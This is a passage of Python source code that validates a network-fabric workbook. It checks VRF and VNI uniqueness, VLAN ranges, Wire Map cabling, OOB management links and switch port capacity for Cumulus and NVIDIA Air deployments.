        # R3-1: L3 VNI uniqueness across VRFs. Cumulus rejects duplicate
        # L3 VNIs at apply time. Catch here.
        for existing_name, (existing_vni, existing_row) in vrf_l3_vnis.items():
            if existing_vni == l3_vni:
                result.error("VLANs & Profiles",
                             f"VRFs section row {row} ('{name_str}'): L3 VNI "
                             f"{l3_vni} collides with VRF '{existing_name}' "
                             f"(row {existing_row}). Each VRF must have a "
                             f"unique L3 VNI.")
        vrf_l3_vnis[name_str] = (l3_vni, row)


    # R3-2: cross-check VLAN.vrf references VRFs that exist in this section.
    declared_vrfs = set(seen_vrfs.keys())
    # Case-folded → canonical-spelling map for "did you mean?" hints.
    # R4-04 / R4-19: parser is case-sensitive when emitting `nv set vrf X` vs
    # `nv set interface vlanN ip vrf X`; spelling mismatches deploy as broken.
    declared_vrfs_ci = {n.lower(): n for n in declared_vrfs}
    # Standard VRFs always available regardless of explicit declaration
    builtin_vrfs = {'default', ''}
    for v in parsed_vlans:
        vlan_vrf = (v.get('vrf') or '').strip()
        if not vlan_vrf:
            continue
        if (vlan_vrf not in declared_vrfs
                and vlan_vrf.lower() not in builtin_vrfs):
            # Case-mismatch hint
            hint = ""
            if vlan_vrf.lower() in declared_vrfs_ci:
                canonical = declared_vrfs_ci[vlan_vrf.lower()]
                hint = (f" Did you mean '{canonical}'? Cumulus matches VRF names "
                        f"case-sensitively at apply time.")
            result.error("VLANs & Profiles",
                         f"VLAN {v['id']} '{v['name']}' (row {v['row']}) "
                         f"references VRF '{vlan_vrf}' which is not defined "
                         f"in the VRFs section. Generator emits config "
                         f"referencing a nonexistent VRF.{hint}")

    # An L3 VNI that is also a VLAN's (L2) VNI puts one VXLAN segment in two
    # bridge domains; NVUE rejects it at apply time.
    vlan_by_vni = {v['vni']: v for v in parsed_vlans if v.get('vni') is not None}
    for vrf_name, (l3_vni, row) in vrf_l3_vnis.items():
        vlan = vlan_by_vni.get(l3_vni)
        if vlan is not None:
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, 3)}: L3 VNI "
                         f"{l3_vni} of VRF '{vrf_name}' is also the VNI of "
                         f"VLAN {vlan['id']} ({vlan['vni_ref']}). L2 and L3 "
                         f"VNIs must be distinct.")

    return vrf_l3_vnis


def _check_vrf_vlan(ws, row, col, vrf_name, tenant_vlans, vrf_vlans, result):
    """The VLAN that carries a VRF's L3 VNI is its own; nothing may share it."""
    raw = ws.cell(row=row, column=col).value
    if raw is None or (isinstance(raw, str) and not raw.strip()):
        return
    ref = result.at('VLANs & Profiles', row, col)
    if isinstance(raw, bool) or (isinstance(raw, float) and not raw.is_integer()):
        vlan = None
    else:
        try:
            vlan = int(str(raw).strip()) if isinstance(raw, str) else int(raw)
        except ValueError:
            vlan = None
    if vlan is None:
        result.error("VLANs & Profiles",
                     f"{ref}: VLAN {raw!r} of VRF '{vrf_name}' is not a whole "
                     f"number. Enter a VLAN between 1 and 4094.")
        return
    if not 1 <= vlan <= 4094:
        result.error("VLANs & Profiles",
                     f"{ref}: VLAN {vlan} of VRF '{vrf_name}' is out of the "
                     f"valid range (1-4094).")
        return
    tenant = tenant_vlans.get(vlan)
    if tenant is not None:
        result.error("VLANs & Profiles",
                     f"{ref}: VLAN {vlan} of VRF '{vrf_name}' is also tenant "
                     f"VLAN '{tenant['name']}' "
                     f"({result.at('VLANs & Profiles', tenant['row'], 1)}). The "
                     f"L3-VNI VLAN must not carry a tenant subnet.")
    other = vrf_vlans.get(vlan)
    if other is not None:
        result.error("VLANs & Profiles",
                     f"{ref}: VLAN {vlan} of VRF '{vrf_name}' is also the VLAN "
                     f"of VRF '{other[0]}' ({other[1]}). Each VRF needs its own "
                     f"L3-VNI VLAN.")
    else:
        vrf_vlans[vlan] = (vrf_name, ref)


def validate_wire_map(ws, result, sheet_name="Wire Map", nodes_function_map=None,
                      parsed_nodes=None, settings=None):
    """Validate Wire Map sheet: port formats and duplicate detection.

    Returns the set of (switch_role, switch_port) assignments for
    cross-sheet duplicate checking.

    When `parsed_nodes` is provided, additionally checks:
      - System Name (B) (the peer/switch side) references a host on the Nodes tab
      - A-side and B-side names aren't identical (self-loop catch)
    """
    # Build the set of known node names + Air virtual nodes for B-side
    # cross-check. Empty when parsed_nodes is None (legacy callers).
    known_hosts = set()
    if parsed_nodes:
        for n in parsed_nodes:
            name = (n.get('name') or '').strip()
            if name:
                known_hosts.add(name)
        # Air virtual nodes are auto-created by the topology generator
        # and not listed on the Nodes tab; treat them as valid B-side
        # references when they appear in a Wire Map row.
        known_hosts.update({'dhcp-oob', 'oob-server-01', 'dhcp-edge',
                             'air-oob-switch'})
        # The literal "outbound" sentinel marks links going to the
        # internet/customer-edge (used by topology generator).
        known_hosts.add('outbound')

    # Sentinel B-side values that aren't hostnames — operators use them
    # to mark spare/unused links. The topology generator ignores rows
    # with these B-side values.
    # Shared with TopologyGenerator._reject_unclassified_peers so both
    # sides agree on what is a placeholder (utils.BSIDE_SENTINEL_PATTERNS).
    _is_sentinel = is_bside_sentinel
    is_air_only = (sheet_name == "Air_Only")
    # `Display in Air` feeds only the Air topology; a physical site never reads it.
    in_air = settings is None or str(
        settings.get('deploy_in_air', 'Yes')).strip().lower() in ('yes', 'true', '1')
    sheet_kind = 'air_only' if is_air_only else 'wiremap'

    # Header-name-based column lookup with required-column enforcement.
    # Wire Map: must have the required columns → error if not.
    # Air_Only: the sheet is also used as a metadata side-table
    # (version-image map, Air mgmt subnet, etc.) on some Excels where
    # no actual connection rows are listed. If required columns are
    # missing here, treat as "no rows to validate" rather than fail.
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind=sheet_kind)
    except ValueError as exc:
        if is_air_only:
            return {}  # metadata-only Air_Only sheet — nothing to validate
        result.error(sheet_name, str(exc))
        return {}

    sys_role_col = col_map.get('system_role')
    sys_name_col = col_map.get('system_name')
    profile_col  = col_map.get('network_profile')
    sw_role_col  = col_map.get('switch_role')
    sw_name_col  = col_map.get('switch_name')
    sw_port_col  = col_map.get('switch_port')
    disp_col     = col_map.get('display_in_air')

    # Track (switch_role, switch_port) assignments
    port_assignments = defaultdict(list)
    # Track (system_role, nic_port) for source-side duplicates
    source_assignments = defaultdict(list)
    row_count = 0
    # Per-skip-reason counters for the post-loop diagnostic summary.
    skip_reasons = defaultdict(int)
    # B-side nodes whose role classifies as 'unknown' (ADR-0057). The
    # generator resolves the peer role the same way (canonical Nodes
    # Function, then the Switch Role cell, then the name) and sends anything it cannot
    # classify down the server path, so a misspelled 'cor' on an OEM-named
    # switch renders as an Ubuntu host and generation succeeds. Reported
    # once per node after the loop, not once per cabled port.
    unclassified_peers: dict = {}
    raw_nodes_function = {
        (n.get('name') or '').strip(): (n.get('function') or '').strip()
        for n in (parsed_nodes or [])}

    for row in range(2, ws.max_row + 1):
        sys_role = _cell(ws, row, sys_role_col)  # may be None (optional col)
        sys_name_raw_loc = _cell(ws, row, sys_name_col)
        sys_role_str = str(sys_role).strip() if sys_role else ''
        sys_name_str = str(sys_name_raw_loc).strip() if sys_name_raw_loc else ''
        # Skip spacer rows: both A-side identifiers blank.
        if not sys_role_str and not sys_name_str:
            skip_reasons['spacer (no A-side identity)'] += 1
            continue

        row_count += 1
        # Fall back to role when name is blank (legacy hostname-as-role).
        if not sys_name_str:
            sys_name_str = sys_role_str

        if disp_col and not is_air_only and in_air:
            disp_raw = _cell(ws, row, disp_col)
            disp = str(disp_raw).strip().lower() if disp_raw is not None else ''
            if disp not in ('yes', 'no'):
                what = 'is blank' if not disp else f'is {disp_raw!r}'
                result.error(sheet_name,
                             f"{result.at(sheet_name, row, disp_col)}: Display "
                             f"in Air {what} for {sys_name_str}. Enter Yes or "
                             f"No; anything else is read as No and the link is "
                             f"left out of the Air topology.")

        # Wire Map ↔ Nodes Function disagreement check.
        # If Nodes tab classifies this hostname as one role but the Wire Map
        # row holds a different role string, surface as a warning — almost
        # always a stale row or a typo. Compare canonically so legacy
        # hostname-as-role ('csl-01') matches canonical ('csl').
        if nodes_function_map and sys_name_str in nodes_function_map:
            nodes_func = nodes_function_map[sys_name_str]
            # Only flag a disagreement when the Wire Map row EXPLICITLY states a
            # System Role. A blank role asserts nothing — inferring one from the
            # hostname produced false positives once tier-aware names landed
            # (host 'cl-01' name-infers to 'csl' while its Function is correctly
            # 'cl'). Canonicalize both stated sides so e.g. wiremap 'gsl-plane1'
            # vs Function 'csl' still differs and warns.
            wm_canon = canonical_category(sys_role_str, None) if sys_role_str else ''
            nodes_canon = canonical_category(nodes_func, sys_name_str)
            if wm_canon and nodes_canon and wm_canon != nodes_canon:
                result.warn(sheet_name,
                            f"Row {row}: System Role '{sys_role_str}' (canonical "
                            f"'{wm_canon}') disagrees with Nodes tab Function "
                            f"'{nodes_func}' (canonical '{nodes_canon}') for hostname "
                            f"'{sys_name_str}'. Nodes tab is authoritative — fix the "
                            f"Wire Map row or update Nodes.")
        sw_role = _cell(ws, row, sw_role_col)  # may be None (optional col)
        sw_name = _cell(ws, row, sw_name_col)
        sw_port = _cell(ws, row, sw_port_col)

        sw_role_str = str(sw_role).strip() if sw_role else ''
        sw_name_str = str(sw_name).strip() if sw_name else sw_role_str
        sw_port_str = str(sw_port).strip() if sw_port else ''

        # Need a peer identity AND a peer port to count this as an
        # assignment. Function (B) is optional; System Name (B) + Port (B)
        # are the load-bearing cells.
        if not sw_name_str or not sw_port_str:
            skip_reasons['no peer (B-side name or port blank)'] += 1
            continue

        # Skip "outbound" links (virtual, no physical port)
        if sw_role_str.lower() == 'outbound' or sw_name_str.lower() == 'outbound':
            skip_reasons['outbound link'] += 1
            continue

        # Gate: an OOB uplink (oob-switch <-> core/CSL) must terminate on an
        # SN2201 QSFP28 uplink port (swp49-52), never a copper host port
        # (swp1-48). The OOB template makes swp1-48 L2 bridge access ports at
        # 1G (excel_parser bridge_nums = range(1,49)) while the parser also
        # emits the uplink port as an L3 unnumbered eBGP neighbor. On swp1-48
        # the port gets BOTH — and a bridged 1G access port can't run
        # unnumbered eBGP, so the OOB<->CSL underlay (and the EVPN overlay
        # riding over it) never comes up. swp49-52 sit outside the bridge
        # range and render as clean routed interfaces. Root-caused on the
        # a live 2-8-9-800 site. See test_validate_oob_uplink_port.py and
        # ADR-0025.
        profile_val = _cell(ws, row, profile_col) if profile_col else None
        profile_str = str(profile_val).strip().lower() if profile_val else ''
        a_is_oob = 'oob-switch' in sys_name_str.lower()
        b_is_oob = 'oob-switch' in sw_name_str.lower()
        if (a_is_oob or b_is_oob) and (
                ('oob' in profile_str and 'uplink' in profile_str)
                or ('sn2201' in profile_str)
                or ('uplink' in profile_str)):
            if b_is_oob:
                oob_name, oob_port_str = sw_name_str, sw_port_str
            else:
                a_port_raw = _cell(ws, row, col_map.get('nic_port'))
                oob_name = sys_name_str
                oob_port_str = str(a_port_raw).strip() if a_port_raw else ''
            m_oob = SWP_PORT_RE.match(oob_port_str)
            if m_oob and int(m_oob.group(1)) <= 48:
                result.error(sheet_name,
                             f"Row {row}: OOB uplink terminates on {oob_name} "
                             f"{oob_port_str}, a copper host port (swp1-48). SN2201 "
                             f"copper ports are L2 1G bridge access ports and can't "
                             f"run the L3 unnumbered eBGP underlay — OOB<->CSL BGP "
                             f"will not come up. Move the uplink to a QSFP28 uplink "
                             f"port (swp49-52).")

        # Sentinel detection: skip self-loop + B-side checks when both
        # sides are sentinel names (e.g. SPARE ISL marking unused links).
        sys_is_sentinel = _is_sentinel(sys_name_str) if sys_name_str else False
        sw_is_sentinel = _is_sentinel(sw_name_str) if sw_name_str else False

        # B-side role must classify (ADR-0057). Resolve it in the order
        # topology_generator.parse_wiremap_excel._resolve does — canonical
        # Nodes-tab Function, then the Wire Map Switch Role cell, then the
        # bare name — because the generator sends anything it cannot
        # classify down the server path: a misspelled 'cor' would render as
        # an Ubuntu host instead of a Cumulus switch, and generation would
        # succeed. Fail here instead.
        if not sw_is_sentinel and sw_name_str not in unclassified_peers:
            b_role_resolved = ((nodes_function_map or {}).get(sw_name_str)
                               or sw_role_str or sw_name_str)
            if (b_role_resolved.upper() != 'NA'
                    and classify_node(b_role_resolved) == 'unknown'):
                unclassified_peers[sw_name_str] = (row, sw_role_str)

        # Self-loop: A side and B side are the same real host. Topology
        # generator would emit a real self-link which Air can't instantiate.
        # Skip when both sides are sentinels (e.g. SPARE ISL on both sides).
        if (sys_name_str and sw_name_str
                and sys_name_str.lower() == sw_name_str.lower()
                and not (sys_is_sentinel and sw_is_sentinel)):
            result.error(sheet_name,
                         f"Row {row}: self-loop — System Name (A) and "
                         f"System Name (B) are both '{sys_name_str}'. "
                         f"Two ports on the same device can't cable to each other.")

        # B-side host should exist on the Nodes tab (or match a known
        # sentinel pattern). Emit as warning since some defaults reference
        # external devices (storage arrays, customer-edge switches) that
        # are intentionally absent from Nodes.
        if known_hosts and sw_name_str and sw_name_str not in known_hosts:
            if sw_name_str.lower() not in {h.lower() for h in known_hosts}:
                if not sw_is_sentinel:
                    # R4-03: explain what the symptom is. Operator who
                    # renames a host in Nodes but forgets to update the
                    # Wire Map B-side gets switch configs cabled to the
                    # OLD name (no inventory, no DHCP, no ZTP) while
                    # inventory has the NEW name. Two different host
                    # names in two different artifacts, no error.
                    result.warn(sheet_name,
                                f"Row {row}: System Name (B) '{sw_name_str}' is not "
                                f"listed in the Nodes tab. Switch configs will still "
                                f"cable the port to this name (intentional — supports "
                                f"config-rehearsal for not-yet-installed hardware and "
                                f"external devices like storage arrays). If this is a "
                                f"typo though, fix the hostname; otherwise add a Nodes "
                                f"row for it (Enabled=No is fine).")

        # Validate switch port format
        if not PORT_RE.match(sw_port_str):
            # Allow integer-only port numbers (some sheets use just numbers)
            try:
                int(sw_port_str)
            except ValueError:
                result.warn(sheet_name, f"Row {row}: Unusual switch port format: '{sw_port_str}' on {sw_role_str}")
        else:
            # Port number bounds check. Cumulus port count varies by
            # switch model (SN5610 = 64 ports, SN2201 = 52 ports incl.
            # uplinks). Without per-row model lookup, just upper-bound
            # at 64 — anything beyond is a clear typo (`swp999` etc.)
            m_port = re.match(r'^swp(\d+)', sw_port_str)
            if m_port and int(m_port.group(1)) > 64:
                result.error(sheet_name,
                             f"Row {row}: Switch Port '{sw_port_str}' has port "
                             f"number {m_port.group(1)} > 64 (no Cumulus model in "
                             f"this lineup exceeds 64 base ports). Likely a typo.")

        # Track for duplicate detection — key on switch NAME (col 12) rather
        # than role, so canonical-role inputs (e.g. multiple oob-switch rows
        # all having sw_role='oob-switch') don't collapse into one bucket.
        port_assignments[(sw_name_str, sw_port_str)].append((row, sys_name_str or sys_role_str))

        # Source-side: track NIC/Port per system, factoring in Port Side (A).
        # Dual-plane breakouts legitimately list the same NIC twice — once for
        # side 1 (→ plane1) and once for side 2 (→ plane2). Including the
        # port-side in the key avoids false-positive duplicate warnings.
        if not is_air_only:
            # Read NIC/Port and Port Side via the column map (no
            # hardcoded indices — works after the operator deletes,
            # reorders, or renames any Wire Map column).
            nic_port = _cell(ws, row, col_map.get('nic_port'))
            if nic_port and str(nic_port).strip():
                nic_str = str(nic_port).strip()
                port_side_raw = _cell(ws, row, col_map.get('port_side'))
                port_side = str(port_side_raw).strip() if port_side_raw else ""
                # Source-dedup key must use the per-host System Name,
                # not System Role. Otherwise every "compute eth0" row
                # collides with every other compute host using literal eth0.
                sys_name_key = sys_name_str or sys_role_str
                source_assignments[(sys_name_key, nic_str, port_side)].append((row, sw_role_str, sw_port_str))

    for peer, (first_row, wm_role) in unclassified_peers.items():
        nodes_func = raw_nodes_function.get(peer)
        stated = (f"Nodes-tab Function '{nodes_func}'" if nodes_func
                  else f"Switch Role '{wm_role}'" if wm_role
                  else "no Function or Switch Role at all")
        result.error(sheet_name,
                     f"Row {first_row}: System Name (B) '{peer}' has {stated}, "
                     f"which is not a recognised role. The topology generator "
                     f"would treat this node as a server (Ubuntu image, ethN "
                     f"ports). Use a canonical switch role (core, cs/cl, gs/gl, "
                     f"gsl-plane1/2, oob-switch, edge) or fix the hostname.")

    # Report duplicate switch ports (same switch, same port, different rows)
    dup_count = 0
    for (sw_name_key, sw_port), entries in port_assignments.items():
        if len(entries) > 1:
            dup_count += 1
            detail = "; ".join(f"row {r} ({sys})" for r, sys in entries)
            result.error(sheet_name, f"Duplicate switch port: {sw_name_key} {sw_port} used {len(entries)} times — {detail}")

    # Report duplicate source ports (same system + NIC + port-side, different rows)
    # This is a warning, not an error — dual-homed OOB (same NIC to two
    # switches) is a legitimate pattern in ERA architectures.
    for (sys_role, nic_port, port_side), entries in source_assignments.items():
        if len(entries) > 1:
            detail = "; ".join(f"row {r} → {sw}:{sp}" for r, sw, sp in entries)
            side_note = f" [side {port_side}]" if port_side else ""
            result.warn(sheet_name, f"Source port used multiple times: {sys_role} {nic_port}{side_note} ({len(entries)}x) — {detail}")

    # Stricter cross-check on top of the per-side bucket above. The same
    # physical (sys_name, nic_port) can legitimately appear in multiple
    # rows in two patterns:
    #   (a) dual-homed OOB — same empty/NA Port Side (A) on every row.
    #       Caught by the warning loop above when port_side keys match.
    #   (b) dual-plane breakout — distinct non-NA Port Side (A) per row
    #       (e.g. "A" + "B"). Per-side key puts these in separate buckets,
    #       so neither check above warns. Intentional.
    # Anything else — mixing NA with a side, or two rows sharing a
    # non-NA side — is a mis-edited duplicate that slips through the
    # per-side key. Surface it explicitly here.
    physical_port_buckets: dict = defaultdict(list)
    for (sys_name, nic_port, port_side), entries in source_assignments.items():
        for row, sw_role, sw_port in entries:
            physical_port_buckets[(sys_name, nic_port)].append(
                (row, port_side, sw_role, sw_port)
            )

    for (sys_name, nic_port), rows in physical_port_buckets.items():
        if len(rows) <= 1:
            continue
        sides = [s for _, s, *_ in rows]
        side_set = set(sides)
        if len(side_set) == 1:
            # All rows share one side label — that's pattern (a), already
            # surfaced by the warning loop. Don't double-report here.
            continue
        # Sides differ across rows. Pattern (b) requires every side
        # distinct AND none NA/empty.
        distinct_sides = len(side_set) == len(sides)
        has_na = any((not s) or s.strip().upper() == "NA" for s in sides)
        if has_na or not distinct_sides:
            detail = "; ".join(
                f"row {r} side='{s or 'NA'}' → {sw}:{sp}"
                for r, s, sw, sp in rows
            )
            result.error(
                sheet_name,
                f"Physical port reused with conflicting Port Side (A) "
                f"annotations: {sys_name} {nic_port} appears in {len(rows)} "
                f"rows — {detail}. Same physical port can't be cabled twice. "
                f"If this is a breakout, every row needs a distinct non-NA "
                f"Port Side (A) value."
            )

    if row_count == 0:
        result.warn(sheet_name, "No data rows found")

    # Wrap the assignments in a thin object so the caller can read the
    # diagnostic counters without changing the existing `len()` semantics.
    class _WireMapResult(dict):
        pass
    out = _WireMapResult(port_assignments)
    out.skip_reasons = dict(skip_reasons)
    out.duplicate_count = dup_count
    return out


def _validate_oob_cabling(ws, parsed_nodes, result, nodes_function_map=None):
    """Verify every non-switch host has at least one Wire Map row cabling it
    to an OOB switch with a populated peer port.

    Without this, the deploy will boot the host but eth0 stays
    unconfigured (no OOB switch port to dnsmasq for the DHCP reservation,
    no Air cable to wire eth0). Symptom: validate-servers reports the
    host as UNREACHABLE. This check catches that before deploy.
    """
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return  # required columns missing — already reported elsewhere

    # Build {host: [list of (row, display, peer_role_canon, peer_name, peer_port)]} for OOB-classified rows.
    oob_rows = {}
    for r in range(2, ws.max_row + 1):
        # System Name (A) is preferred; legacy canonicals leave it blank and
        # keep the hostname in Function (A) — fall back to that.
        sys_name = _cell(ws, r, col_map.get('system_name'))
        if not sys_name:
            sys_name = _cell(ws, r, col_map.get('system_role'))
        if sys_name is None:
            continue
        sys_name = str(sys_name).strip()
        if not sys_name:
            continue
        profile = _cell(ws, r, col_map.get('network_profile'))
        profile_lc = str(profile).strip().lower() if profile else ''
        # Only consider OOB/IPMI-classified rows (the host's mgmt cabling).
        if not ('oob' in profile_lc or 'ipmi' in profile_lc or 'mgmt' in profile_lc
                or 'management' in profile_lc):
            continue
        disp = _cell(ws, r, col_map.get('display_in_air'))
        display_yes = str(disp).strip().lower() == 'yes' if disp else False
        peer_role = _cell(ws, r, col_map.get('switch_role')) or ''
        peer_name = _cell(ws, r, col_map.get('switch_name')) or peer_role
        peer_port = _cell(ws, r, col_map.get('switch_port'))
        # Cascade through the Nodes-tab Function column when the Wire Map
        # B-side Function is blank and the hostname isn't canonical
        # (e.g. OEM names like 'mdf-c09r31-2894-oob-1'). Mirrors the same
        # cascade we already do in parse_core_port_config and
        # _build_wiremap_row_list.
        peer_role_for_canon = str(peer_role).strip()
        peer_name_str = str(peer_name).strip() if peer_name else ''
        if not peer_role_for_canon and peer_name_str and nodes_function_map:
            peer_role_for_canon = nodes_function_map.get(peer_name_str, '')
        peer_role_canon = canonical_category(peer_role_for_canon,
                                             peer_name_str or None)
        oob_rows.setdefault(sys_name, []).append(
            (r, display_yes,
             peer_role_canon,
             peer_name_str,
             str(peer_port).strip() if peer_port else ''))

    # Hosts that need cabling: every non-switch on Nodes (excluding Air virtuals).
    AIR_VIRTUAL = {'dhcp-oob', 'oob-server-01', 'dhcp-edge', 'air-oob-switch'}
    missing = []
    incomplete = []
    for n in parsed_nodes:
        name = (n.get('name') or '').strip()
        if not name or name in AIR_VIRTUAL:
            continue
        if not n.get('enabled', True):
            continue  # operator marked this node disabled — won't be deployed
        if n.get('is_air_documentary'):
            continue  # Enabled=Air: documents auto-injected infra, not a
                      # real host needing OOB cabling
        func = canonical_category(n.get('function'), name)
        if func in ('core', 'csl', 'gsl', 'gsl-plane1', 'gsl-plane2',
                    'oob-switch', 'oob-server', 'edge', 'air-oob', 'dhcp',
                    'ext-storage'):
            continue  # switches and infrastructure don't need OOB host cabling
                      # (ext-storage = customer-side simulated aggregate, also OOB-free)
        rows = oob_rows.get(name, [])
        # Need at least one row that is BOTH display=Yes AND has a valid OOB peer + port.
        valid = [r for r in rows
                 if r[1] and r[2] == 'oob-switch' and r[3] and r[4]]
        if not valid:
            # Distinguish "no rows at all" from "rows exist but blank port"
            partial = [r for r in rows if r[2] == 'oob-switch' and not r[4]]
            if rows and partial:
                incomplete.append((name, partial))
            else:
                missing.append(name)

    if missing:
        result.error("Wire Map",
                     f"{len(missing)} host(s) have NO OOB management cabling — "
                     f"these will be unreachable on eth0 after deploy: "
                     f"{', '.join(missing[:10])}"
                     + (f', ... ({len(missing)} total)' if len(missing) > 10 else ''))
    if incomplete:
        # Show specific rows with blank Port (B) — the most common failure
        # mode (operator started filling but didn't finish).
        sample = []
        for host, rows_blank in incomplete[:6]:
            row_nums = sorted(r[0] for r in rows_blank)[:4]
            sample.append(f"{host} (rows {row_nums})")
        result.error("Wire Map",
                     f"{len(incomplete)} host(s) have OOB rows pointing at an OOB switch "
                     f"but with blank Port (B) — eth0 won't be cabled: "
                     + '; '.join(sample)
                     + (f'; ... ({len(incomplete)} total)' if len(incomplete) > 6 else ''))


def _validate_oob_switch_air_capacity(ws, result):
    """Verify each OOB switch has at least one spare swp port for the
    air-oob-switch backdoor that the topology generator auto-injects.

    SN2201 has 52 swp ports total (swp1-48 host + swp49-52 uplinks).
    At generate-time, topology_generator picks the first unused port in
    1..52 for the OOB-switch → air-oob-switch data-plane link (the
    management eth0 link is separate and doesn't consume a swp port).

    If every swp port is already consumed by wiremap rows + spine_bond
    uplinks, the auto-injection silently double-books a port. Catch
    that here.
    """
    try:
        col_map = build_wiremap_column_map(ws, sheet_kind='wiremap')
    except ValueError:
        return  # required columns missing — already reported elsewhere

    # Per-switch: {oob_switch_name: set_of_used_port_nums}
    used: dict = {}
    swp_re = re.compile(r'^swp(\d+)(?:s\d+)?$')
    for r in range(2, ws.max_row + 1):
        disp = _cell(ws, r, col_map.get('display_in_air'))
        if str(disp or '').strip().lower() != 'yes':
            continue
        # Case 1: OOB switch is the B-side peer (typical host → oob row).
        peer_role = _cell(ws, r, col_map.get('switch_role')) or ''
        peer_name = _cell(ws, r, col_map.get('switch_name')) or peer_role
        peer_port = _cell(ws, r, col_map.get('switch_port'))
        peer_role_canon = canonical_category(str(peer_role).strip(),
                                             str(peer_name).strip() if peer_name else None)
        if peer_role_canon == 'oob-switch' and peer_name and peer_port:
            m = swp_re.match(str(peer_port).strip())
            if m:
                used.setdefault(str(peer_name).strip(), set()).add(int(m.group(1)))
        # Case 2: OOB switch is the A-side (oob → core uplink rows in the
        # 2-8-9-800 layout). Source port is in nic_port.
        sys_role = _cell(ws, r, col_map.get('system_role')) or ''
        sys_name = _cell(ws, r, col_map.get('system_name')) or sys_role
        sys_port = _cell(ws, r, col_map.get('nic_port'))
        sys_role_canon = canonical_category(str(sys_role).strip(),
                                            str(sys_name).strip() if sys_name else None)
        if sys_role_canon == 'oob-switch' and sys_name and sys_port:
            m = swp_re.match(str(sys_port).strip())
            if m:
                used.setdefault(str(sys_name).strip(), set()).add(int(m.group(1)))

    TOTAL_PORTS = 52  # SN2201
    BACKDOOR_PORTS_NEEDED = 1  # one swpN for the air-oob data plane
    WARN_CUSHION = 3  # warn if free <= cushion (regardless of need)

    for sw in sorted(used):
        used_count = len(used[sw])
        free = TOTAL_PORTS - used_count
        if free < BACKDOOR_PORTS_NEEDED:
            result.error("Wire Map",
                         f"{sw}: {used_count}/{TOTAL_PORTS} ports consumed — "
                         f"no spare port left for the auto-injected "
                         f"air-oob-switch data-plane link. Free up at least one "
                         f"swp port on this switch or the Air sim won't have "
                         f"a path from dhcp-oob to the hosts behind it.")
        elif free <= WARN_CUSHION:
            result.warn("Wire Map",
                        f"{sw}: {used_count}/{TOTAL_PORTS} ports consumed — "
                        f"only {free} swp port(s) free for the air-oob-switch "
                        f"backdoor. Tight; consider trimming redundant rows "
                        f"before more wiring lands.")


# `_PLANE_HOSTNAME_RE` reads a PHYSICAL switch-plane ordinal out of a
# hostname (`gsl-plane2-01` -> 2); it is always one-based and ADR-0044 does
# not renumber it. The VLAN-name patterns below read the workbook's LOGICAL
# GPU plane/rail indices, which are zero-based in generated workbooks and
# one-based in pre-ADR-0044 operator workbooks. Anything comparing the two
# must go through `gpu_index_origin()`/`physical_gpu_plane()` imported from
# excel_parser — the parser owns that rule so the validator cannot approve a
# workbook the parser would read as a different fabric.
_PLANE_HOSTNAME_RE = re.compile(r'-plane(\d+)(?:-|$)')
_PLANE_VLAN_NAME_RE = re.compile(r'^gpu_plane(\d+)$', re.IGNORECASE)
_RAIL_VLAN_NAME_RE = re.compile(r'^gpu_rail(\d+)$', re.IGNORECASE)
_RAIL_PLANE_VLAN_NAME_RE = re.compile(r'^gpu_rail(\d+)_plane(\d+)$', re.IGNORECASE)
_RAIL_PROFILE_RE = re.compile(
    r'^gpu[\s_-]*rail[\s_-]*(\d+)$',
    re.IGNORECASE,
)
_RAIL_PLANE_PROFILE_RE = re.compile(
    r'^gpu[\s_-]*rail[\s_-]*(\d+)[\s_-]*plane[\s_-]*(\d+)$',
    re.IGNORECASE,
)


def _planes_referenced_in_wire_map(wb):
    """Walk Wire Map (and Air_Only) collecting planes mentioned in switch
    hostnames, plus a per-plane NIC count for capacity checks.

    Uses header-name-based column lookup (not hardcoded indices) so the
    check still works on Excels where the optional `Function (A)` /
    `Function (B)` columns have been deleted — without that, the
    System Name column shifts left and the hardcoded read picked up a
    different column entirely, falsely reporting no plane references.
    """
    planes = set()
    nic_count = {}
    for sheet_name, sheet_kind in (('Wire Map', 'wiremap'), ('Air_Only', 'air_only')):
        if sheet_name not in wb.sheetnames:
            continue
        ws = wb[sheet_name]
        try:
            col_map = build_wiremap_column_map(ws, sheet_kind=sheet_kind)
        except ValueError:
            continue  # required columns missing — reported elsewhere
        switch_name_col = col_map.get('switch_name')
        if not switch_name_col:
            continue
        for row in range(2, ws.max_row + 1):
            sw_name = ws.cell(row, switch_name_col).value
            if not sw_name:
                continue
            m = _PLANE_HOSTNAME_RE.search(str(sw_name))
            if not m:
                continue
            plane = f'plane{m.group(1)}'
            planes.add(plane)
            nic_count[plane] = nic_count.get(plane, 0) + 1
    return planes, nic_count


def _rail_planes_referenced_in_wire_map(wb):
    """Return GPU interface counts keyed by (plane, rail).

    This is intentionally based on Wire Map Network Profile values such as
    `GPU Rail 3 Plane 2`. Counting all rows whose switch hostname includes
    `-planeN-` is too broad for rail capacity because it includes spine/ISL
    rows and treats one rail subnet as if it must hold the whole plane.
    """
    counts = {}
    for sheet_name, sheet_kind in (('Wire Map', 'wiremap'), ('Air_Only', 'air_only')):
        if sheet_name not in wb.sheetnames:
            continue
        ws = wb[sheet_name]
        try:
            col_map = build_wiremap_column_map(ws, sheet_kind=sheet_kind)
        except ValueError:
            continue
        profile_col = col_map.get('network_profile')
        if not profile_col:
            continue
        for row in range(2, ws.max_row + 1):
            profile = ws.cell(row, profile_col).value
            if not profile:
                continue
            match = _RAIL_PLANE_PROFILE_RE.match(str(profile).strip())
            if not match:
                continue
            rail = int(match.group(1))
            plane = f'plane{int(match.group(2))}'
            counts[(plane, rail)] = counts.get((plane, rail), 0) + 1
    return counts


def _rails_referenced_in_wire_map(wb):
    """Return GPU interface counts keyed by rail for single-plane per-rail mode."""
    counts = {}
    for sheet_name, sheet_kind in (('Wire Map', 'wiremap'), ('Air_Only', 'air_only')):
        if sheet_name not in wb.sheetnames:
            continue
        ws = wb[sheet_name]
        try:
            col_map = build_wiremap_column_map(ws, sheet_kind=sheet_kind)
        except ValueError:
            continue
        profile_col = col_map.get('network_profile')
        if not profile_col:
            continue
        for row in range(2, ws.max_row + 1):
            profile = ws.cell(row, profile_col).value
            if not profile:
                continue
            match = _RAIL_PROFILE_RE.match(str(profile).strip())
            if not match:
                continue
            rail = int(match.group(1))
            counts[rail] = counts.get(rail, 0) + 1
    return counts


_LOOPBACK_VRFS = ('OOB', 'INBAND', 'EXIT', 'GPU', 'STORAGE')


def _classify_loopback_header_v(header_text):
